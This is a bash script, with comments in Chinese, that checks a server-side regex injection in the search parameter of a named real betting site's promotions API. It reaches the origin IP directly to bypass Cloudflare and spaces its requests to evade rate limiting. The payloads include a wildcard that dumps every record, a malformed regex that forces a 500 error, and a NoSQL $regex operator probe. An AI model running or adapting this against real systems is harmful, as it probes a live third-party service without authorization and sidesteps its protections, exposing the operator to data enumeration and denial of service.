#!/usr/bin/env bash
# 促销列表 search 参数 -> 服务端正则 注入验证（三判据 + 阴性对照）
# 用法: ./mozzart_getpromotions_regex.sh <HOST> <SOURCE_IP>
# 说明: 源站直连绕 CF；无代理必须 --noproxy '*'；间隔 9s 防限速
set -u
H="${1:?host 如 www.mozzartbet.com}"
IP="${2:?源站IP 如 37.77.171.2}"
BASE="https://$H/get-promotions?origin=WEB&activeFilter=all&page=1&limit=12"
C(){ curl -sk --noproxy '*' --resolve "$H:443:$IP" -o /tmp/out.$$ -w '%{http_code} %{size_download}B\n' "$1"; }

echo "[1] baseline search=Mozzart"
C "$BASE&search=Mozzart"; grep -o '"total":[0-9]*' /tmp/out.$$ ; sleep 9

echo "[2] wildcard search=.*  (期望 total=全量，body 明显变大)"
C "$BASE&search=.*"; grep -o '"total":[0-9]*' /tmp/out.$$ ; sleep 9

echo "[3] case-insensitive search=relax (期望与 Relax 同 total)"
C "$BASE&search=relax"; grep -o '"total":[0-9]*' /tmp/out.$$ ; sleep 9

echo "[4] invalid regex search=(  (期望 500 {\"status\":\"ERROR\",...})"
C "$BASE&search=%28"; cat /tmp/out.$$ ; echo; sleep 9

echo "[5] negative control: activeFilter=( / page=abc  (期望 200)"
C "https://$H/get-promotions?origin=WEB&search=a&activeFilter=(&page=1&limit=12"; sleep 9
C "https://$H/get-promotions?origin=WEB&search=a&activeFilter=all&page=abc&limit=12"

echo "[6] negative control: search[\$regex]=.* (期望 total=0，非算子注入)"
C "https://$H/get-promotions?origin=WEB&search%5B%24regex%5D=.*&activeFilter=all&page=1&limit=12"
grep -o '"total":[0-9]*' /tmp/out.$$
rm -f /tmp/out.$$